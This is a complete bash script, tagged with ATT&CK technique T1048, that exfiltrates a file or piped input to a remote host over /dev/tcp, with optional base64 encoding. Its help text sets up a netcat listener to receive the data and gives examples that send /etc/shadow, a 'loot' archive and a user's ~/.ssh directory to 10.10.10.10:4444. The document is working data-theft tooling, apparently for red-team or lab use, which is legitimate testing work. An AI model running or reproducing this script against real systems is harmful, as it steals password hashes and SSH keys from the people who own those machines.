#!/usr/bin/env bash
# ATT&CK: T1048 - Exfiltration Over C2 Channel
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") [options] <file> <host> <port>

  <file>    File to exfiltrate (use - to read from stdin)
  <host>    Receiver IP or hostname
  <port>    Receiver port

Options:
  -b        Base64-encode before sending (use for binary files)
  -h        Show this help

Receiver setup (before running this script):
  nc -lvnp <port> > received_file
  nc -lvnp <port> | base64 -d > received_file   (if -b used)

Examples:
  $(basename "$0") /etc/shadow 10.10.10.10 4444
  $(basename "$0") -b /tmp/loot.tar.gz 10.10.10.10 4444
  tar czf - /home/user/.ssh | $(basename "$0") - 10.10.10.10 4444
EOF
    exit 1
}

BASE64=false

while getopts ":bh" opt; do
    case $opt in
        b) BASE64=true ;;
        h) usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done
shift $((OPTIND - 1))

[[ $# -eq 3 ]] || usage
FILE=$1
HOST=$2
PORT=$3

if [[ "$FILE" != "-" ]]; then
    [[ -f "$FILE" ]] || { echo -e "${RED}[-] File not found: $FILE${RESET}" >&2; exit 2; }
    SIZE=$(wc -c < "$FILE")
    echo -e "${YELLOW}[*] Sending $FILE ($SIZE bytes) → $HOST:$PORT${RESET}"
else
    echo -e "${YELLOW}[*] Sending stdin → $HOST:$PORT${RESET}"
fi

if [[ "$BASE64" == true ]]; then
    echo -e "${YELLOW}[*] Base64 encoding enabled${RESET}"
    if [[ "$FILE" == "-" ]]; then
        base64 | cat > /dev/tcp/"$HOST"/"$PORT"
    else
        base64 "$FILE" > /dev/tcp/"$HOST"/"$PORT"
    fi
else
    if [[ "$FILE" == "-" ]]; then
        cat > /dev/tcp/"$HOST"/"$PORT"
    else
        cat "$FILE" > /dev/tcp/"$HOST"/"$PORT"
    fi
fi

echo -e "${GREEN}[+] Transfer complete${RESET}"
